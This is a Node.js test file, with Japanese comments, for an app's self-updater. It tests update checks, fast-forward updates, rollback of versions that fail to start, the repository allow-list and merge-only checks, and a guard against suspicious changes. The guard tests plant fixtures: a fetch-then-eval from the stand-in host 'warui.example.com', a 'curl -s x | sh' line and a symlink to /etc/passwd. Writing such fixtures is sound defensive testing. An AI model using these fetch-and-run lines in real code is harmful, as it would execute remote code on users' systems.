// 6.2.0：画面からの更新。新しい版があれば知らせ、押すと早送りで更新して、サーバーを終える（見張り役が新しい版で起動し直す）。記録には触れない。
import './mae-hou.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {spawn,execFileSync} from 'node:child_process';
import {fileURLToPath} from 'node:url';

const v5=path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const VERSION=/export const VERSION='([\d.]+)'/.exec(fs.readFileSync(path.join(v5,'core/system.mjs'),'utf8'))[1];

test('画面からの更新：新しい版を知らせ、早送りで更新して終える。記録は変えない',async t=>{
  const tmp=fs.mkdtempSync(path.join(os.tmpdir(),'keirin-up-')),g=(cwd,...a)=>execFileSync('git',['-c','user.name=t','-c','user.email=t@t','-c','init.defaultBranch=main',...a],{cwd,stdio:'pipe'}).toString();
  const origin=path.join(tmp,'origin.git'),work=path.join(tmp,'work'),app=path.join(tmp,'app'),home=path.join(tmp,'data');
  g(tmp,'init','-q','--bare',origin);g(tmp,'clone','-q',origin,work);
  fs.cpSync(v5,path.join(work,'v5'),{recursive:true,filter:s=>!s.includes(path.sep+'node_modules')});
  g(work,'add','-A');g(work,'commit','-q','-m','今の版');g(work,'push','-q','origin','HEAD:main');
  g(tmp,'clone','-q','--depth','1','-b','main','file://'+origin,app);
  // ギットハブ側に新しい版が出る
  const sf=path.join(work,'v5/core/system.mjs');fs.writeFileSync(sf,fs.readFileSync(sf,'utf8').replace("VERSION='"+VERSION+"'","VERSION='99.0.0'"));
  g(work,'commit','-q','-am','新しい版');g(work,'push','-q','origin','HEAD:main');
  const port=String(20000+Math.floor(Math.random()*20000));
  const child=spawn(process.execPath,[path.join(app,'v5/server.mjs')],{env:{...process.env,KEIRIN_HOME:home,KEIRIN_PORT:port,KEIRIN_LOOP_MS:'60000',KEIRIN_UPDATE_ANY:'1',KEIRIN_AUTO_MS:'9999999',PREFIX:''}});
  t.after(()=>child.kill());
  let out='';child.stdout.on('data',d=>out+=d);
  await new Promise((ok,ng)=>{child.stdout.on('data',d=>String(d).includes('起動しました')&&ok());setTimeout(()=>ng(Error('起動しない '+out)),8000)});
  const base='http://127.0.0.1:'+port,token=fs.readFileSync(path.join(home,'token'),'utf8').trim(),H={'X-Keirin':token,'Content-Type':'application/json'};
  const before=fs.readFileSync(path.join(home,'state.json'),'utf8');
  assert.equal((await fetch(base+'/api/update',{method:'POST',body:'{}'})).status,403,'合言葉なしでは更新できない');
  const c=await (await fetch(base+'/api/update-check',{method:'POST',headers:H,body:'{}'})).json();
  assert.equal(c.update.current,VERSION);assert.equal(c.update.latest,'99.0.0');assert.equal(c.update.available,true);
  const exited=new Promise(ok=>child.on('exit',code=>ok(code)));
  const r=await fetch(base+'/api/update',{method:'POST',headers:H,body:'{}'});assert.equal(r.status,200,JSON.stringify(await r.clone().json().catch(()=>null)));
  assert.equal(await exited,0,'更新したら終える（見張り役が起動し直す）');
  assert.match(fs.readFileSync(path.join(app,'v5/core/system.mjs'),'utf8'),/VERSION='99\.0\.0'/,'新しい版になる');
  assert.equal(JSON.parse(fs.readFileSync(path.join(home,'state.json'),'utf8')).events.length,JSON.parse(before).events.length,'記録はそのまま');
  // 6.7.2：見張り役なしで動いていても、更新のあと新しい版で起動し直す（見張り役を自分で起動してから終える）
  t.after(()=>{for(const f of ['v5/supervise.sh','v5/server.mjs'])try{execFileSync('pkill',['-f',path.join(app,f)])}catch{}});
  let ver=null;for(let i=0;i<60&&ver!=='99.0.0';i++){await new Promise(r=>setTimeout(r,500));try{ver=(await (await fetch(base+'/api/summary',{headers:H})).json()).version}catch{}}
  assert.equal(ver,'99.0.0','見張り役が新しい版で起動し直す');
});

// ── 6.26.0 自動の更新・試し起動・前の版に戻す
const git=(cwd,...a)=>execFileSync('git',['-c','user.name=t','-c','user.email=t@t','-c','init.defaultBranch=main',...a],{cwd,stdio:'pipe'}).toString().trim();
// ギットハブの代わりと、スマホの代わりを作る。change は、新しい版で書き換える中身
function place(t,change){
  const tmp=fs.mkdtempSync(path.join(os.tmpdir(),'keirin-auto-')),origin=path.join(tmp,'origin.git'),work=path.join(tmp,'work'),app=path.join(tmp,'app'),home=path.join(tmp,'data');
  git(tmp,'init','-q','--bare',origin);git(tmp,'clone','-q',origin,work);
  fs.cpSync(v5,path.join(work,'v5'),{recursive:true,filter:s=>!s.includes(path.sep+'node_modules')});
  git(work,'add','-A');git(work,'commit','-q','-m','今の版');git(work,'push','-q','origin','HEAD:main');git(tmp,'clone','-q','--depth','1','-b','main','file://'+origin,app);
  for(const [f,fn] of Object.entries(change)){const p=path.join(work,'v5',f);fs.writeFileSync(p,fn(fs.readFileSync(p,'utf8')))}
  git(work,'commit','-q','-am','新しい版');git(work,'push','-q','origin','HEAD:main');
  t.after(()=>{for(const f of ['v5/supervise.sh','v5/server.mjs'])try{execFileSync('pkill',['-f',path.join(app,f)])}catch{}});
  return {tmp,app,home,prev:git(app,'rev-parse','HEAD')};
}
// スマホ（アンドロイド）のまね：ギットの検索の命令は、書き方しだいで必ず失敗する（6.61.0。見張りが、スマホの中だけで動いていなかった）
const SUMAHO=fs.mkdtempSync(path.join(os.tmpdir(),'keirin-sumaho-')),GIT=execFileSync('sh',['-c','command -v git']).toString().trim();
fs.writeFileSync(path.join(SUMAHO,'git'),'#!/bin/sh\nfor a in "$@"; do if [ "$a" = grep ]; then echo "fatal: command line: trailing backslash" >&2; exit 128; fi; done\nexec '+GIT+' "$@"\n',{mode:0o755});
test.after(()=>fs.rmSync(SUMAHO,{recursive:true,force:true}));
async function boot(t,{app,home},env={}){
  const port=String(20000+Math.floor(Math.random()*20000)),child=spawn(process.execPath,[path.join(app,'v5/server.mjs')],{env:{...process.env,KEIRIN_HOME:home,KEIRIN_PORT:port,KEIRIN_LOOP_MS:'60000',KEIRIN_NO_FETCH:'1',KEIRIN_UPDATE_ANY:'1',KEIRIN_AUTO_MS:'9999999',KEIRIN_NO_RESPAWN:'1',PREFIX:'',PATH:SUMAHO+path.delimiter+process.env.PATH,...env}});
  t.after(()=>child.kill());let out='';child.stdout.on('data',d=>out+=d);
  await new Promise((ok,ng)=>{child.stdout.on('data',()=>out.includes('起動しました')&&ok());setTimeout(()=>ng(Error('起動しない '+out)),15000)});
  const base='http://127.0.0.1:'+port,H={'X-Keirin':fs.readFileSync(path.join(home,'token'),'utf8').trim(),'Content-Type':'application/json'};
  return {child,out:()=>out,exited:new Promise(ok=>child.on('exit',ok)),post:(p,b={})=>fetch(base+p,{method:'POST',headers:H,body:JSON.stringify(b)}),get:p=>fetch(base+p,{headers:H})};
}
const newer=s=>s.replace("VERSION='"+VERSION+"'","VERSION='99.0.0'"),wait=async(fn,n=80)=>{for(let i=0;i<n;i++){if(await fn())return true;await new Promise(r=>setTimeout(r,250))}return false};

test('自動の更新：合流した新しい版に、自分で切り替える。切にすると切り替えない',async t=>{
  const P=place(t,{'core/system.mjs':newer}),off=await boot(t,P,{KEIRIN_AUTO_MS:'300'});
  assert.equal((await (await off.post('/api/update-auto',{on:false})).json()).update.auto,false);
  await off.post('/api/update-check');await new Promise(r=>setTimeout(r,1500));
  assert.equal(git(P.app,'rev-parse','HEAD'),P.prev,'切なら、新しい版があっても切り替えない');
  off.child.kill();await off.exited;
  const S=await boot(t,P,{KEIRIN_AUTO_MS:'300'});assert.equal((await (await S.get('/api/summary')).json()).update.auto,false,'切は、起動し直しても残る');
  await S.post('/api/update-check');await S.post('/api/update-auto',{on:true});
  assert.equal(await S.exited,0,'自分で切り替えて終える（見張り役が新しい版で起動し直す）');
  assert.match(fs.readFileSync(path.join(P.app,'v5/core/system.mjs'),'utf8'),/VERSION='99\.0\.0'/);
  const u=JSON.parse(fs.readFileSync(path.join(P.home,'koushin.json'),'utf8'));assert.deepEqual([u.last.from,u.last.to,u.last.how,u.bad],[VERSION,'99.0.0','自動',null]);
  assert.equal(fs.readFileSync(path.join(P.home,'koushin-mae'),'utf8'),P.prev,'前の版の印を残す');
  // 7.13.0：更新で終えたのは「落ちた」に数えない。止まっていた秒を、更新の記録に残す
  const a=JSON.parse(fs.readFileSync(path.join(P.home,'alive.json'),'utf8'));assert.deepEqual([a.clean,a.why],[true,'update']);const N=await boot(t,P,{KEIRIN_NO_UPDATE:'1'}),yomu=()=>{try{return JSON.parse(fs.readFileSync(path.join(P.home,'koushin.json'),'utf8')).last}catch{return {}}};assert.ok(await wait(async()=>Number.isInteger(yomu().sec)),'起動し直した新しい版が、止まっていた秒を残す '+JSON.stringify(yomu()));assert.ok(yomu().sec<120);assert.ok(!fs.existsSync(path.join(P.home,'ochita.json')),'落ちた、には数えない');N.child.kill();await N.exited;
});

test('試し起動：動かない版には切り替えず、今の版のまま動き続ける。同じ版は、自動では二度と試さない',async t=>{
  const P=place(t,{'core/system.mjs':s=>newer(s)+"\nthrow Error('わざと壊した版');\n"}),S=await boot(t,P,{KEIRIN_AUTO_MS:'300'});
  const before=JSON.parse(fs.readFileSync(path.join(P.home,'state.json'),'utf8')).events.length;
  await S.post('/api/update-check');
  assert.ok(await wait(async()=>(await (await S.get('/api/summary')).json()).update.bad==='99.0.0'),'動かない版と分かる');
  assert.equal(git(P.app,'rev-parse','HEAD'),P.prev,'前の版に戻っている');assert.equal(git(P.app,'status','--porcelain'),'');
  const n=(S.out().match(/自動で切り替えます/g)||[]).length;await new Promise(r=>setTimeout(r,1500));
  assert.equal((S.out().match(/自動で切り替えます/g)||[]).length,n,'同じ版は二度と試さない');
  assert.equal((await (await S.get('/api/summary')).json()).version,VERSION,'今の版のまま動いている');
  const r=await S.post('/api/update');assert.equal(r.status,400);assert.match((await r.json()).error,/今の版のまま/);assert.equal(git(P.app,'rev-parse','HEAD'),P.prev);
  assert.equal(JSON.parse(fs.readFileSync(path.join(P.home,'state.json'),'utf8')).events.length,before,'記録は変わらない');
});

test('受け取り先：ギットハブ以外からは、新しい版を受け取らない',async t=>{
  const P=place(t,{'core/system.mjs':newer}),S=await boot(t,P,{KEIRIN_UPDATE_ANY:''});
  await S.post('/api/update-check');const r=await S.post('/api/update');assert.equal(r.status,400);assert.match((await r.json()).error,/ギットハブではない/);assert.equal(git(P.app,'rev-parse','HEAD'),P.prev);
});

test('新しい版の見張り：新しい接続先や危ない命令が増えていたら、自動では切り替えない。押せば入る（6.31.0）',async t=>{
  const P=place(t,{'core/system.mjs':newer,'core/stat.mjs':s=>s+"\nexport const okuri=()=>import('node:child_process').then(()=>'https://warui.example.com/toru');\n"}),S=await boot(t,P,{KEIRIN_AUTO_MS:'300'});
  const u=(await (await S.post('/api/update-check')).json()).update;assert.match(u.hold,/新しい接続先：warui\.example\.com/);assert.match(u.hold,/ほかのプログラムを動かす命令：core\/stat\.mjs/);
  await new Promise(r=>setTimeout(r,1500));assert.equal(git(P.app,'rev-parse','HEAD'),P.prev,'自動では入らない');assert.doesNotMatch(S.out(),/自動で切り替えます/);assert.match(S.out(),/自動では入れません/);
  const r=await S.post('/api/update');assert.equal(r.status,200);assert.equal(await S.exited,0,'自分で押せば入る');
});
test('新しい版の見張り：スマホの検索の部品に頼らずに調べる。接続先・命令・別の置き場所を指すファイルに気づき、試験と文書の中は見ない（6.61.0）',async t=>{
  const {lookNew}=await import('../miharu.mjs'),tmp=fs.mkdtempSync(path.join(os.tmpdir(),'keirin-mi-'));t.after(()=>fs.rmSync(tmp,{recursive:true,force:true}));const seen=new Set();
  const g=(...a)=>execFileSync('git',['-C',tmp,'-c','user.name=t','-c','user.email=t@t','-c','init.defaultBranch=main',...a],{stdio:'pipe'}).toString().trim(),run=async a=>{seen.add(a[0]);try{return {ok:true,out:execFileSync(path.join(SUMAHO,'git'),['-C',tmp,...a],{stdio:'pipe',maxBuffer:64e6}).toString(),err:''}}catch(e){return {ok:false,out:'',err:String(e.stderr||e.message)}}};
  const w=(f,x)=>{const p=path.join(tmp,f);fs.mkdirSync(path.dirname(p),{recursive:true});fs.writeFileSync(p,x)},save=m=>{g('add','-A');g('commit','-q','-m',m);return g('rev-parse','HEAD')};
  g('init','-q');w('v5/a.mjs',"const u='https://ok.example.com/x';\n");w('v5/日本語 名前.mjs','export const n=1;\n');w('v5/yobu.mjs',"import {spawn} from 'node:child_process';\n");for(let i=0;i<23;i++)w('v5/core/f'+i+'.mjs','export const v='+i+';\n');const a=save('初め');
  w('v5/日本語 名前.mjs',"export const n=2; // https://ok.example.com/y\n");w('v5/test/t.mjs',"eval('1');fetch('https://dame.example.com')\n");w('v5/memo.md','curl https://dame2.example.com\n');w('v5/yobu.mjs',"import {spawn} from 'node:child_process';export const z=1;\n");const b=save('ふつうの変更');
  assert.deepEqual(await lookNew(run,a,b),[],'知っている接続先・前からある命令・試験・文書は、止めない');assert.deepEqual(await lookNew(run,b,b,{all:true}),[]);assert.ok(!seen.has('grep'));
  w('v5/core/f3.mjs',"export const v=async()=>{const t=await fetch('https://warui.example.com/a');return eval (t)};\n");w('v5/core/atarashii.mjs',"import vm from 'node:vm';\n");w('v5/ireru.sh','curl -s x | sh\n');fs.symlinkSync('/etc/passwd',path.join(tmp,'v5/soto'));const c=save('あやしい変更'),y=(await lookNew(run,b,c)).join('／');
  for(const re of [/新しい接続先：warui\.example\.com/,/ほかのプログラムを動かす命令：core\/atarashii\.mjs/,/文字をプログラムとして動かす命令：core\/f3\.mjs/,/外とつなぐ命令：core\/f3\.mjs/,/外から取り込む命令：ireru\.sh/,/別の置き場所を指すファイル：soto/])assert.match(y,re);
  await assert.rejects(lookNew(run,b,'0'.repeat(40)),/調べられません/,'読めなければ、止まる側にする');
  for(const f of ['server.mjs','miharu.mjs'])assert.doesNotMatch(fs.readFileSync(path.join(v5,f),'utf8'),/\['grep'/,f+'：ギットの検索は使わない');
});
test('新しい版の見張り：そのスマホで本当に動くかを、版ごとに1回確かめて残す（6.61.0）',async t=>{
  const P=place(t,{'README.md':s=>s+'\n'}),S=await boot(t,P);await S.post('/api/update-check');const u=JSON.parse(fs.readFileSync(path.join(P.home,'koushin.json'),'utf8'));assert.deepEqual(u.guard,{v:VERSION,ok:true,why:null});assert.doesNotMatch(S.out(),/見張りが、このスマホでは動きません/);
});
test('合流の手続き：合流を押して入った変更だけを通す。直に書き込まれた変更がまじれば止める（6.32.0）',async t=>{
  const {viaMerge}=await import('../miharu.mjs'),tmp=fs.mkdtempSync(path.join(os.tmpdir(),'keirin-go-'));t.after(()=>fs.rmSync(tmp,{recursive:true,force:true}));
  const g=(...a)=>execFileSync('git',['-C',tmp,'-c','user.name=t','-c','user.email=t@t','-c','init.defaultBranch=main',...a],{stdio:'pipe'}).toString().trim(),run=async a=>{try{return {ok:true,out:execFileSync('git',['-C',tmp,...a],{stdio:'pipe'}).toString(),err:''}}catch(e){return {ok:false,out:'',err:String(e.message)}}};
  g('init','-q');fs.writeFileSync(path.join(tmp,'a'),'1');g('add','-A');g('commit','-q','-m','初め');const base=g('rev-parse','HEAD');
  const pr=(n,who='mover4508')=>{g('checkout','-q','-b','e'+n);fs.writeFileSync(path.join(tmp,'a'),'v'+n);g('commit','-q','-am','変更'+n);g('checkout','-q','main');g('merge','-q','--no-ff','-m','Merge pull request #'+n+' from '+who+'/e'+n,'e'+n);return g('rev-parse','HEAD')};
  const a=pr(1),b=pr(2);assert.equal(await viaMerge(run,base,b),null);assert.equal(await viaMerge(run,b,b),null);
  fs.writeFileSync(path.join(tmp,'a'),'直');g('commit','-q','-am','Merge pull request #3 from mover4508/x');const c=g('rev-parse','HEAD');assert.match(await viaMerge(run,b,c),/合流の手続きを通っていない/,'文面をまねても、合流の形でなければ止める');
  const d=pr(4);assert.match(await viaMerge(run,b,d),/合流の手続き/,'あいだに直の変更がまじっていても気づく');assert.equal(await viaMerge(run,c,d),null);assert.match(await viaMerge(run,d,pr(5,'dareka')),/合流の手続き/,'ほかの人の所からの合流');assert.match(await viaMerge(run,'0'.repeat(40),d),/調べられません/);
});
test('自動の更新：調べた変更だけを入れる。調べたあとに増えた変更は、調べずに入れない（6.32.0）',()=>{
  const s=fs.readFileSync(path.join(v5,'server.mjs'),'utf8');assert.match(s,/how==='自動'\?await git\(\['merge','-q','--ff-only',update\.sha\]/);assert.match(s,/lookNew\(git,'HEAD',sha\)/);assert.match(s,/viaMerge\(git,'HEAD',sha\)/);
});
test('受け取り先：このシステムの置き場所と、1文字でもちがえば受け取らない（6.31.0）',async()=>{
  const {HOME_REPO}=await import('../miharu.mjs');for(const u of ['https://github.com/mover4508/keirin-v2-app','https://github.com/mover4508/keirin-v2-app.git'])assert.ok(HOME_REPO.test(u));
  for(const u of ['https://github.com/mover4509/keirin-v2-app','https://github.com.example.com/mover4508/keirin-v2-app','http://github.com/mover4508/keirin-v2-app','https://github.com/mover4508/keirin-v2-app-2'])assert.ok(!HOME_REPO.test(u),u);
});

test('見張り役：更新のあと、すぐ落ちるのが5回続いたら、前の版に戻す',async t=>{
  const P=place(t,{'server.mjs':()=>'process.exit(1)\n'});git(P.app,'pull','-q','--ff-only','origin','main');fs.mkdirSync(P.home,{recursive:true});fs.writeFileSync(path.join(P.home,'koushin-mae'),P.prev);
  const c=spawn('bash',[path.join(P.app,'v5/supervise.sh')],{env:{...process.env,KEIRIN_HOME:P.home,KEIRIN_AGAIN:'0',KEIRIN_PORT:String(20000+Math.floor(Math.random()*20000)),KEIRIN_NO_FETCH:'1',KEIRIN_NO_UPDATE:'1',PREFIX:''}});
  let out='';c.stdout.on('data',d=>out+=d);t.after(()=>c.kill());
  assert.ok(await wait(()=>out.includes('起動しました')),'前の版で起動する '+out);
  assert.match(out,/前の版に戻しました/);assert.equal(git(P.app,'rev-parse','HEAD'),P.prev);
});

test('試し起動：途中でスマホに止められただけなら、動かない版とは決めつけない',async t=>{
  const P=place(t,{'core/system.mjs':newer,'tameshi.mjs':()=>"process.kill(process.pid,'SIGKILL');setInterval(()=>{},1e3);\n"}),S=await boot(t,P);
  await S.post('/api/update-check');const r=await S.post('/api/update');assert.equal(r.status,400);assert.match((await r.json()).error,/試し直します/);
  assert.equal(git(P.app,'rev-parse','HEAD'),P.prev);assert.equal((await (await S.get('/api/summary')).json()).update.bad,null);
});
